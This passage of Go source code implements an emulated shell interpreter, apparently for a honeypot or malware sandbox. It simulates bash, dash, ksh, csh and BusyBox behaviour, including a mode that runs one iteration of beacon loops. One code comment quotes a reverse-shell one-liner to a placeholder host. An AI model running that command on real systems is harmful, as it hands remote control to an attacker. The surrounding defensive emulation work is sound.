			return s.assignReadonly(f.err, variant, name, false)
		}
		s.applyDecl(name, val, hasVal, appendVal, isLocal, markExport, unExport)
		if markRO {
			s.markReadonly(name)
		}
		return -1
	}

	for _, assign := range c.Args {
		if assign.Naked && assign.Name == nil && assign.Value != nil {
			flag, err := s.literal(ctx, assign.Value)
			if err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			switch {
			case flag == "-p":
				printMode = true
			case flag == "+x":
				unExport = true
				markExport = false
			case strings.HasPrefix(flag, "-") && strings.ContainsAny(flag, "xr"):
				markExport = markExport || strings.Contains(flag, "x")
				markRO = markRO || strings.Contains(flag, "r")
			case strings.HasPrefix(flag, "-") || strings.HasPrefix(flag, "+"):
				// Flags such as -r, -i, -g are accepted.
			default:
				name, val, hasEq := strings.Cut(flag, "=")
				if !syntax.ValidName(name) {
					s.errorf(f.err, "%s: `%s': not a valid identifier", variant, flag)
					return 1
				}
				hasArgs = true
				if st := apply(name, val, hasEq, false); st >= 0 {
					return st
				}
			}
			continue
		}
		if assign.Name == nil {
			continue
		}
		hasArgs = true
		name := assign.Name.Value
		if assign.Array != nil {
			if err := s.assignArray(ctx, name, assign.Array, assign.Append); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			continue
		}
		var val string
		if !assign.Naked {
			var err error
			if val, err = s.literal(ctx, assign.Value); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
		}
		if st := apply(name, val, !assign.Naked, assign.Append); st >= 0 {
			return st
		}
	}

	if !hasArgs || printMode {
		switch {
		case variant == "readonly" || markRO && variant != "local":
			s.printVars(f.out, "readonly")
		case variant == "export" || variant == "declare" || variant == "typeset":
			s.printVars(f.out, "export")
		default:
		}
	}
	return 0
}

func (s *Shell) applyDecl(name, val string, hasVal, appendVal, isLocal, markExport, unExport bool) {
	if isLocal && len(s.localScopes) > 0 {
		scope := s.localScopes[len(s.localScopes)-1]
		if _, saved := scope[name]; !saved {
			oldVal, existed := s.Vars[name]
			scope[name] = savedVar{val: oldVal, existed: existed, exported: s.Export[name]}
		}
	}
	if hasVal {
		if appendVal {
			s.setVar(name, s.Vars[name]+val)
		} else {
			s.setVar(name, val)
		}
	}
	if markExport {
		s.Export[name] = true
	}
	if unExport {
		delete(s.Export, name)
	}
}

func (s *Shell) binary(ctx context.Context, c *syntax.BinaryCmd, f fds) int {
	switch c.Op {
	case syntax.AndStmt, syntax.OrStmt:
		s.stmt(ctx, c.X, f)
		if (s.Status == 0) == (c.Op == syntax.AndStmt) && !s.halted(ctx) {
			s.stmt(ctx, c.Y, f)
		}
		return s.Status
	case syntax.Pipe, syntax.PipeAll:
		// Stages run one after another, each reading what the last wrote.
		buf := &limitedBuffer{max: vfs.MaxBytes}
		left := f
		left.out = buf
		if c.Op == syntax.PipeAll {
			left.err = buf
		}
		s.stmt(ctx, c.X, left)
		right := f
		right.in = &buf.Buffer
		s.stmt(ctx, c.Y, right)
		return s.Status
	default:
		s.unsupported("binary_cmd", c.Op.String())
		return 2
	}
}

func (s *Shell) ifClause(ctx context.Context, c *syntax.IfClause, f fds) int {
	for ; c != nil; c = c.Else {
		if len(c.Cond) > 0 { // "else" has no condition
			s.stmts(ctx, c.Cond, f)
			if s.Status != 0 || s.halted(ctx) {
				continue
			}
		}
		s.stmts(ctx, c.Then, f)
		return s.Status
	}
	return 0
}

func (s *Shell) whileClause(ctx context.Context, c *syntax.WhileClause, f fds) int {
	// An unconditional watchdog loop (e.g. `while true; do ... sleep 30; done`)
	// with no outer exit path would spin until maxSteps because simulated sleep
	// returns immediately; run one full iteration so payloads and beacons execute
	// without looping hundreds of times.
	singleShot := isDaemonSleepLoop(c)
	status := 0
	for !s.halted(ctx) {
		s.stmts(ctx, c.Cond, f)
		if (s.Status == 0) == c.Until || s.halted(ctx) {
			break
		}
		s.stmts(ctx, c.Do, f)
		status = s.Status
		if s.loopDone() || singleShot {
			break
		}
	}
	return status
}

func isDaemonSleepLoop(c *syntax.WhileClause) bool {
	if len(c.Cond) != 1 || c.Cond[0].Negated || len(c.Cond[0].Redirs) > 0 {
		return false
	}
	condCall, ok := c.Cond[0].Cmd.(*syntax.CallExpr)
	if !ok || len(condCall.Args) != 1 || len(condCall.Assigns) > 0 {
		return false
	}
	condWord := condCall.Args[0].Lit()
	if c.Until {
		if condWord != "false" {
			return false
		}
	} else if condWord != "true" && condWord != ":" {
		return false
	}
	hasSleep := false
	hasExitPath := false
	for _, st := range c.Do {
		syntax.Walk(st, func(n syntax.Node) bool {
			if hasExitPath || n == nil {
				return false
			}
			switch node := n.(type) {
			case *syntax.FuncDecl, *syntax.Subshell:
				return false
			case *syntax.ForClause, *syntax.WhileClause:
				// Inner loops can contain their own break without exiting the outer loop.
				return false
			case *syntax.CallExpr:
				if len(node.Args) > 0 {
					switch node.Args[0].Lit() {
					case "break", "exit", "return":
						hasExitPath = true
						return false
					case "sleep":
						hasSleep = true
					default:
					}
				}
			default:
			}
			return true
		})
	}
	return hasSleep && !hasExitPath
}

func (s *Shell) forClause(ctx context.Context, c *syntax.ForClause, f fds) int {
	switch loop := c.Loop.(type) {
	case *syntax.WordIter:
		if loop.Name == nil {
			s.unsupported("for_iter", source(c))
			return 2
		}
		items := s.Params[1:]
		if loop.InPos.IsValid() {
			var err error
			if items, err = s.fields(ctx, loop.Items); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
		}
		status := 0
		for _, v := range items {
			s.Vars[loop.Name.Value] = v
			s.stmts(ctx, c.Do, f)
			status = s.Status
			if s.loopDone() || s.halted(ctx) {
				break
			}
		}
		return status
	case *syntax.CStyleLoop:
		return s.cStyleFor(ctx, loop, c.Do, f)
	default:
		s.unsupported("for_loop", fmt.Sprintf("%T", c.Loop))
		s.errorf(f.err, "syntax error")
		return 2
	}
}

func (s *Shell) cStyleFor(ctx context.Context, loop *syntax.CStyleLoop, body []*syntax.Stmt, f fds) int {
	if loop.Init != nil {
		if _, err := s.arith(ctx, loop.Init); err != nil {
			s.errorf(f.err, "%v", err)
			return 1
		}
	}
	status := 0
	for !s.halted(ctx) {
		s.steps++
		if loop.Cond != nil {
			cond, err := s.arith(ctx, loop.Cond)
			if err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			if cond == 0 {
				break
			}
		}
		s.stmts(ctx, body, f)
		status = s.Status
		if s.loopDone() || s.halted(ctx) {
			break
		}
		if loop.Post != nil {
			if _, err := s.arith(ctx, loop.Post); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
		}
	}
	return status
}

// loopDone accounts for break and continue at the end of a loop body, and
// reports whether the loop must end.
func (s *Shell) loopDone() bool {
	switch {
	case s.brk > 0:
		s.brk--
		return true
	case s.cont > 1:
		s.cont--
		return true
	case s.cont == 1:
		s.cont = 0
	default: // nothing pending
	}
	return false
}

func (s *Shell) caseClause(ctx context.Context, c *syntax.CaseClause, f fds) int {
	word, err := s.literal(ctx, c.Word)
	if err != nil {
		s.errorf(f.err, "%v", err)
		return 1
	}
	for _, item := range c.Items {
		for _, w := range item.Patterns {
			pat, err := s.pattern(ctx, w)
			if err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			if match(pat, word) {
				s.stmts(ctx, item.Stmts, f)
				return s.Status
			}
		}
	}
	return 0
}

func (s *Shell) call(ctx context.Context, c *syntax.CallExpr, f fds) int {
	s.steps++
	if s.aliasCall(ctx, c, f) {
		return s.Status
	}
	args, err := s.fields(ctx, c.Args)
	if err != nil {
		s.errorf(f.err, "%v", err)
		return 1
	}
	vars := make(map[string]string, len(c.Assigns))
	for _, assign := range c.Assigns {
		if assign.Name == nil {
			s.unsupported("array_assign", source(assign))
			continue
		}
		if assign.Array != nil {
			if err := s.assignArray(ctx, assign.Name.Value, assign.Array, assign.Append); err != nil {
				s.errorf(f.err, "%v", err)
				return 1
			}
			continue
		}
		v, err := s.literal(ctx, assign.Value)
		if err != nil {
			s.errorf(f.err, "%v", err)
			return 1
		}
		if s.readonly[assign.Name.Value] {
			return s.assignReadonly(f.err, "", assign.Name.Value, len(args) > 0)
		}
		if assign.Append {
			vars[assign.Name.Value] = s.Vars[assign.Name.Value] + v
		} else {
			vars[assign.Name.Value] = v
		}
	}
	if len(args) == 0 {
		for k, v := range vars {
			s.setVar(k, v)
		}
		return s.Status
	}

	if body := s.funcs[args[0]]; body != nil {
		if s.depth >= maxDepth {
			s.errorf(f.err, "%s: maximum function nesting level exceeded", args[0])
			return 1
		}
		savedParams := s.Params
		s.Params = append([]string{s.Params[0]}, args[1:]...)
		s.localScopes = append(s.localScopes, make(map[string]savedVar))
		s.depth++
		s.stmt(ctx, body, f)
		s.depth--
		scope := s.localScopes[len(s.localScopes)-1]
		s.localScopes = s.localScopes[:len(s.localScopes)-1]
		for k, old := range scope {
			if old.existed {
				s.Vars[k] = old.val
			} else {
				delete(s.Vars, k)
			}
			if old.exported {
				s.Export[k] = true
			} else {
				delete(s.Export, k)
			}
		}
		s.Params, s.ret = savedParams, false
		return s.Status
	}
	if b := s.builtin(args[0]); b != nil {
		for k, v := range vars {
			s.setVar(k, v)
		}
		return b(ctx, &Proc{Sh: s, Args: args, Env: s.env(), Stdin: f.in, Stdout: f.out, Stderr: f.err, PID: s.PID})
	}
	env := s.env()
	maps.Copy(env, vars)
	return s.exec(ctx, args, env, f)
}

// exec runs the program named by args[0].
func (s *Shell) exec(ctx context.Context, args []string, env map[string]string, f fds) int {
	name := args[0]
	origPath, progPath, err := s.lookPathResolved(name)
	if err != nil {
		return s.notFound(f, name, err)
	}
	node, err := s.FS.Stat(progPath)
	if err != nil {
		s.errorf(f.err, "%s: No such file or directory", name)
		return 127
	}
	proc := &Proc{Sh: s, Path: progPath, Args: args, Env: env, Stdin: f.in, Stdout: f.out, Stderr: f.err, PID: s.fork()}
	if (node.Data == nil && node.Size > 0) || node.Origin != "" { // not overwritten (or moved/copied base binary)
		cmd := s.Cmds[progPath]
		if cmd == nil && origPath != progPath {
			cmd = s.Cmds[origPath]
		}
		if cmd == nil && node.Origin != "" {
			cmd = s.Cmds[node.Origin]
		}
		if cmd == nil {
			cmd = s.systemCmd(progPath)
		}
		if cmd != nil {
			if s.ExecDelay != nil {
				s.ExecDelay(ctx, progPath)
			}
			return s.runProc(ctx, proc, origPath, cmd)
		}
	}
	data, err := s.FS.ReadFile(progPath)
	if err != nil || node.Mode&0o111 == 0 {
		if s.Dialect == DialectCsh {
			printf(f.err, "%s: Permission denied.\n", name)
			return 1
		}
		if s.Dialect == DialectBash || s.Dialect == DialectDash || s.Dialect == DialectAsh {
			s.errorf(f.err, "%s: Permission denied", name)
		} else {
			s.errorf(f.err, "%s: cannot execute", name)
		}
		return 126
	}

	interp, ok := shebang(data)
	switch {
	case !ok && isText(data):
		if _, err := s.FS.Real("/bin/sh"); err == nil {
			interp = "/bin/sh"
		} else {
			interp = "/usr/bin/sh"
		}
	case !ok:
		return s.runProc(ctx, proc, origPath, s.delegateUnknown)
	default: // the script names its interpreter
	}
	interpPath, err := s.FS.Real(interp)
	if err != nil {
		if _, rp, extErr := s.fileExt(interp); extErr == nil {
			interpPath, err = rp, nil
		}
	}
	if err != nil {
		if s.Dialect == DialectBash {
			s.errorf(f.err, "%s: %s: bad interpreter: No such file or directory", name, interp)
			return 126
		}
		s.errorf(f.err, "%s: %s", name, s.notFoundWords())
		return 127
	}
	if cmd := s.Cmds[interpPath]; cmd != nil {
		proc.Path = interpPath
		proc.Args = append([]string{interp, progPath}, args[1:]...)
		return s.runProc(ctx, proc, origPath, cmd)
	}
	return s.runProc(ctx, proc, origPath, s.delegateUnknown)
}

// runProc invokes fn with s.FS.ProcSelf scoped to proc so Linux /proc/self
// reflects the executing command (its argv, comm, PID, PPID, and exe) rather
// than the parent shell.
func (s *Shell) runProc(ctx context.Context, proc *Proc, origPath string, fn Command) int {
	if s.FS != nil {
		prev := s.FS.ProcSelf
		s.FS.ProcSelf = &vfs.ProcSelf{
			Parent:  prev,
			PID:     proc.PID,
			PPID:    s.PID,
			Comm:    procComm(origPath, proc.Args),
			Cmdline: procCmdline(proc.Args),
			Exe:     proc.Path,
		}
		defer func() { s.FS.ProcSelf = prev }()
	}
	return fn(ctx, proc)
}

func procComm(origPath string, args []string) string {
	name := path.Base(origPath)
	if (name == "" || name == "." || name == "/") && len(args) > 0 {
		name = path.Base(args[0])
	}
	if len(name) > 15 {
		name = name[:15]
	}
	return name
}

func procCmdline(args []string) string {
	if len(args) == 0 {
		return ""
	}
	return strings.Join(args, "\x00") + "\x00"
}

func (s *Shell) delegateUnknown(ctx context.Context, proc *Proc) int {
	if s.Unknown == nil {
		return 126
	}
	return s.Unknown(ctx, proc)
}

// shebang returns the interpreter a "#!" line names.
func shebang(data []byte) (string, bool) {
	line, ok := strings.CutPrefix(string(data[:min(len(data), 128)]), "#!")
	if !ok {
		return "", false
	}
	line, _, _ = strings.Cut(line, "\n")
	fields := strings.Fields(line)
	if len(fields) == 0 {
		return "", false
	}
	return fields[0], true
}

// isText reports whether data looks like a text file.
func isText(data []byte) bool {
	return !slices.Contains(data[:min(len(data), 512)], 0)
}

// systemDirs are the directories whose stock programs are interchangeable:
// a distribution may ship lspci in /sbin or /usr/bin, but it is the same lspci.
var systemDirs = []string{"/usr/bin", "/bin", "/usr/sbin", "/sbin"}

// systemCmd returns the native program for a stock binary at p in a system
// directory when the environment registered it under a sibling system
// directory, so a handler need not enumerate every place a distribution might
// install it. Paths outside systemDirs (/usr/xpg4/bin, /opt/...) are distinct
// programs and must be registered explicitly.
func (s *Shell) systemCmd(p string) Command {
	dir, name := path.Split(p)
	if !slices.Contains(systemDirs, path.Clean(dir)) {
		return nil
	}
	for _, d := range systemDirs {
		if cmd := s.Cmds[path.Join(d, name)]; cmd != nil {
			return cmd
		}
	}
	return nil
}

// lookPath resolves name to a program file, searching PATH if name has no
// slash.
func (s *Shell) lookPath(name string) (string, error) {
	_, realPath, err := s.lookPathResolved(name)
	return realPath, err
}

func (s *Shell) lookPathResolved(name string) (origPath, realPath string, err error) {
	if strings.Contains(name, "/") {
		return s.fileExt(s.abs(name))
	}
	for dir := range strings.SplitSeq(s.Vars["PATH"], ":") {
		if dir == "" {
			dir = "."
		}
		if cand, rp, fErr := s.fileExt(s.abs(path.Join(dir, name))); fErr == nil {
			return cand, rp, nil
		}
	}
	return "", "", vfs.ErrNotExist
}

// fileExt resolves cand as a regular file, trying each PathExt suffix when
// the bare name is missing.
func (s *Shell) fileExt(cand string) (origPath, realPath string, err error) {
	rp, err := s.file(cand)
	if err == nil {
		return cand, rp, nil
	}
	for _, ext := range s.PathExt {
		if rp, extErr := s.file(cand + ext); extErr == nil {
			return cand + ext, rp, nil
		}
	}
	return cand, "", err
}

// file resolves p and reports an error unless it is a regular file.
func (s *Shell) file(p string) (string, error) {
	rp, err := s.FS.Real(p)
	if err != nil {
		return "", err
	}
	node, err := s.FS.Stat(rp)
	if err != nil {
		return "", err
	}
	if node.Mode.IsDir() {
		return "", vfs.ErrIsDir
	}
	if !node.Mode.IsRegular() {
		return "", vfs.ErrNotExist
	}
	return rp, nil
}

// Bash is /usr/bin/bash as a program.
func Bash(ctx context.Context, p *Proc) int {
	return runSubShell(ctx, p, DialectBash)
}

// Sh is /usr/bin/sh (ksh93 on Solaris 11.2) as a program.
func Sh(ctx context.Context, p *Proc) int {
	return runSubShell(ctx, p, DialectKsh)
}

// POSIXSh is BSD /bin/sh (or OpenBSD /bin/ksh) as a program.
func POSIXSh(ctx context.Context, p *Proc) int {
	return runSubShell(ctx, p, DialectPOSIX)
}

// isDirText is how the shell reports running a directory: bash before 5.3
// says "is a directory" in its own words, later releases use strerror.
func (s *Shell) isDirText() string {
	if s.Dialect == DialectBash && !s.Bash.atLeast(5, 3) {
		return "is a directory"
	}
	return "Is a directory"
}

// startCmdString prepares s to run a -c command string. Bash before 5.1
// numbers such a string from line 0 and so omits the first line's number.
func (s *Shell) startCmdString() {
	s.cmdString = true
	if s.Dialect == DialectBash && !s.Bash.atLeast(5, 1) {
		s.lineBase = -1
	}
}

// exitWord is what interactive bash prints as it ends: logout for a login
// shell, exit otherwise.
func (s *Shell) exitWord() string {
	if strings.HasPrefix(s.Params[0], "-") {
		return "logout"
	}
	return "exit"
}

// programPath is the path a program named name runs from, as bash reports
// itself in $BASH: name itself if it holds a slash, else its place on PATH.
func (s *Shell) programPath(name string) string {
	if strings.Contains(name, "/") {
		return name
	}
	if orig, _, err := s.lookPathResolved(name); err == nil {
		return orig
	}
	return name
}

// DashSh is the Debian Almquist shell, /bin/sh on Debian and Ubuntu, as a
// program.
func DashSh(ctx context.Context, p *Proc) int {
	return runSubShell(ctx, p, DialectDash)
}

// AshSh is the FreeBSD Almquist shell, /bin/sh on FreeBSD and DragonFly, as
// a program.
func AshSh(ctx context.Context, p *Proc) int {
	return runSubShell(ctx, p, DialectAsh)
}

// BusyBoxSh is BusyBox ash/sh as a program.
func BusyBoxSh(ctx context.Context, p *Proc) int {
	return runSubShell(ctx, p, DialectBusyBox)
}

func hasBusyBox(fsys *vfs.FS) bool {
	if fsys == nil {
		return false
	}
	_, err := fsys.Stat("/bin/busybox")
	return err == nil
}

// notFound reports that the program name could not be found or run, as the
// shell words it, and returns the resulting status.
func (s *Shell) notFound(f fds, name string, err error) int {
	switch {
	case s.Dialect == DialectCsh:
		printf(f.err, "%s: %s\n", name, cshExecError(err))
		return 1
	case strings.Contains(name, "/") && errors.Is(err, vfs.ErrIsDir):
		if s.Dialect == DialectDash || s.Dialect == DialectAsh {
			s.errorf(f.err, "%s: Permission denied", name)
		} else {
			s.errorf(f.err, "%s: %s", name, s.isDirText())
		}
		return 126
	case s.Dialect != DialectBash:
		s.errorf(f.err, "%s: %s", name, s.notFoundWords())
	case strings.Contains(name, "/"):
		s.errorf(f.err, "%s: No such file or directory", name)
	default:
		s.errorf(f.err, "%s: command not found", name)
	}
	return 127
}

// freeBSDFamily reports whether fsys is FreeBSD or DragonFly, whose /bin/sh
// is the FreeBSD Almquist shell.
func freeBSDFamily(fsys *vfs.FS) bool {
	if fsys == nil {
		return false
	}
	for _, p := range []string{"/bin/freebsd-version", "/sbin/hammer2"} {
		if _, err := fsys.Stat(p); err == nil {
			return true
		}
	}
	return false
}

// notFoundWords is what follows the name of a command the shell cannot find.
func (s *Shell) notFoundWords() string {
	if s.zos {
		return "FSUM7351 not found"
	}
	return "not found"
}

// hasFile reports whether name exists in fsys.
func hasFile(fsys *vfs.FS, name string) bool {
	if fsys == nil {
		return false
	}
	_, err := fsys.Stat(name)
	return err == nil
}

func hasDash(fsys *vfs.FS) bool {
	if fsys == nil {
		return false
	}
	if _, err := fsys.Stat("/bin/dash"); err == nil {
		return true
	}
	_, err := fsys.Stat("/usr/bin/dash")
	return err == nil
}

func hasBash(fsys *vfs.FS) bool {
	if _, err := fsys.Stat("/bin/bash"); err == nil {
		return true
	}
	_, err := fsys.Stat("/usr/bin/bash")
	return err == nil
}

func runSubShell(ctx context.Context, proc *Proc, dialect Dialect) int {
	if proc.Sh.depth >= maxDepth {
		proc.Errorf("%s: maximum recursion depth exceeded", path.Base(proc.Args[0]))
		return 1
	}
	child := proc.Sh.sub(true)
	child.Status = 0
	child.Dialect = dialect
	child.depth = proc.Sh.depth + 1
	child.Stdin, child.Stdout, child.Stderr = proc.Stdin, proc.Stdout, proc.Stderr
	child.Vars = maps.Clone(proc.Env)
	if child.Vars == nil {
		child.Vars = make(map[string]string)
	}
	child.Export = make(map[string]bool)
	for k := range proc.Env {
		child.Export[k] = true
	}
	if child.Vars["IFS"] == "" {
		child.Vars["IFS"] = " \t\n"
	}
	child.PID = proc.PID
	child.Params = []string{proc.Args[0]} // as invoked: sh, or /bin/sh
	child.lineBase, child.lineno, child.interactive, child.cmdString, child.script = 0, 0, false, false, false
	child.SetBash(proc.Sh.Bash, proc.Sh.programPath(proc.Args[0]))
	defer child.closeSockets(proc.Sh.sockets)

	args := proc.Args[1:]
	interactive := false // -i
	stdinScript := false // -s: the script is stdin, and the operands its arguments
	for len(args) > 0 && strings.HasPrefix(args[0], "-") && args[0] != "-c" {
		if args[0] == "--" {
			args = args[1:]
			break
		}
		if args[0] == "--version" && dialect == DialectBash && child.Bash.Version != "" {
			printf(proc.Stdout, "%s", child.Bash.versionText())
			return 0
		}
		if !strings.HasPrefix(args[0], "--") {
			interactive = interactive || strings.ContainsRune(args[0], 'i')
			stdinScript = stdinScript || strings.ContainsRune(args[0], 's')
		}
		args = args[1:]
	}
	if stdinScript {
		child.Params = append(child.Params, args...)
	}
	childPrompt := func(cur *Shell) string {
		if v := cur.Vars["PS1"]; v != "" {
			return v
		}
		if cur.posixMode() {
			return `\s-\v\$ ` // bash as sh reads no rc file, so keeps its default
		}
		if dialect == DialectBash {
			if proc.Sh.promptFn != nil {
				return proc.Sh.promptFn(cur)
			}
			return `\s-\v\$ `
		}
		if cur.FS.Superuser() {
			return "# "
		}
		return "$ "
	}
	var src string
	switch {
	case len(args) > 0 && args[0] == "-c":
		if len(args) < 2 {
			proc.Errorf("%s: -c: option requires an argument", child.Params[0])
			return 2
		}
		src = args[1]
		if len(args) > 2 {
			child.Params = slices.Clone(args[2:])
		}
		child.startCmdString()
	case len(args) > 0 && !stdinScript:
		data, err := child.FS.ReadFile(proc.Abs(args[0]))
		if err != nil {
			if dialect == DialectBash {
				proc.Errorf("%s: %s: No such file or directory", child.Params[0], args[0])
				return 127
			}
			proc.Errorf("%s: %s: cannot open", child.Params[0], args[0])
			return 1
		}
		src = trimBinaryPayload(data)
		child.Params = slices.Clone(args)
		child.script = true
	case proc.Terminal() && proc.Stdin == proc.Sh.Stdin:
		if proc.Sh.flushCommand != nil {
			proc.Sh.flushCommand()
		}
		child.TTY = proc.Sh.TTY
		if proc.Sh.ttyOut != nil {
			child.Stdout = proc.Sh.ttyOut
		}
		if proc.Sh.ttyErr != nil {
			child.Stderr = proc.Sh.ttyErr
		}
		return child.RunInteractive(ctx, nil, childPrompt)
	case isSocket(proc.Stdin):
		// A reverse shell, such as bash -i >& /dev/tcp/HOST/PORT 0>&1.
		var prompt func(*Shell) string
		if interactive {
			switch dialect {
			case DialectBash:
				printf(child.Stderr, "%s: cannot set terminal process group (%d): Inappropriate ioctl for device\n%s: no job control in this shell\n",
					child.Params[0], proc.Sh.PID, child.Params[0])
			case DialectDash:
				printf(child.Stderr, "%s: 0: can't access tty; job control turned off\n", child.Params[0])
			default:
			}
			prompt = childPrompt
		}
		child.steps = proc.Sh.steps
		child.RunStream(ctx, proc.Stdin, prompt)
		proc.Sh.steps = child.steps
		return child.Status
	default:
		data, err := io.ReadAll(io.LimitReader(proc.Stdin, vfs.MaxBytes))
		if err != nil {
			return 1
		}
		src = trimBinaryPayload(data)
	}
	child.steps = proc.Sh.steps
	child.eval(ctx, src, fds{in: child.Stdin, out: child.Stdout, err: child.Stderr})
	proc.Sh.steps = child.steps
	return child.Status
}

// trimBinaryPayload strips any trailing binary archive (such as a Makeself or
// shar gzip/tar payload appended after `exit $res`) starting at the line that
// contains the first NUL byte. The full file stays intact on VFS so commands
// like `head`/`dd`/`tail` invoked by the script read the complete payload.
func trimBinaryPayload(data []byte) string {
	head, _, found := bytes.Cut(data, []byte{0})
	if !found {
		return string(data)
	}
	cut := bytes.LastIndexByte(head, '\n')
	if cut < 0 {
		return string(head)
	}
	return string(head[:cut+1])
}

func (s *Shell) setVar(name, val string) {
	if len(val) > maxVarBytes {
		val = val[:maxVarBytes]
	}
	s.Vars[name] = val
}

func (s *Shell) assignArray(ctx context.Context, name string, arr *syntax.ArrayExpr, appendElems bool) error {
	if s.Arrays == nil {
		s.Arrays = make(map[string][]string)
	}
	var elems []string
	if appendElems {
		elems = slices.Clone(s.Arrays[name])
	}
	for _, elem := range arr.Elems {
		if elem.Value == nil {
			continue
		}
		if elem.Index != nil {
			idx, err := s.arith(ctx, elem.Index)
			if err != nil {
				return err
			}
			if idx < 0 || idx > 4096 {
				continue
			}
			val, err := s.literal(ctx, elem.Value)
			if err != nil {
				return err
			}
			for int64(len(elems)) <= idx {
				elems = append(elems, "")
			}
			elems[idx] = val
			continue
		}
		fields, err := s.fields(ctx, []*syntax.Word{elem.Value})
		if err != nil {
			return err
		}
		elems = append(elems, fields...)
	}
	s.Arrays[name] = elems
	if len(elems) > 0 {
		s.setVar(name, elems[0])
	} else {
		delete(s.Vars, name)
	}
	return nil
}

func splitTimeUsage(elapsed time.Duration) (user, sys time.Duration) {
	if elapsed <= 0 {
		return 0, 0
	}
	if elapsed <= time.Millisecond {
		return 0, elapsed
	}
	user = min(elapsed/10, 4*time.Millisecond)
	sys = min(elapsed*4/10, 15*time.Millisecond)
	if user+sys > elapsed {
		sys = elapsed - user
	}
	return user, sys
}

func formatBashDuration(d time.Duration) string {
	ms := max(d.Round(time.Millisecond), 0)
	mins := ms / time.Minute
	rem := ms % time.Minute
	return fmt.Sprintf("%dm%d.%03ds", mins, rem/time.Second, (rem%time.Second)/time.Millisecond)
}
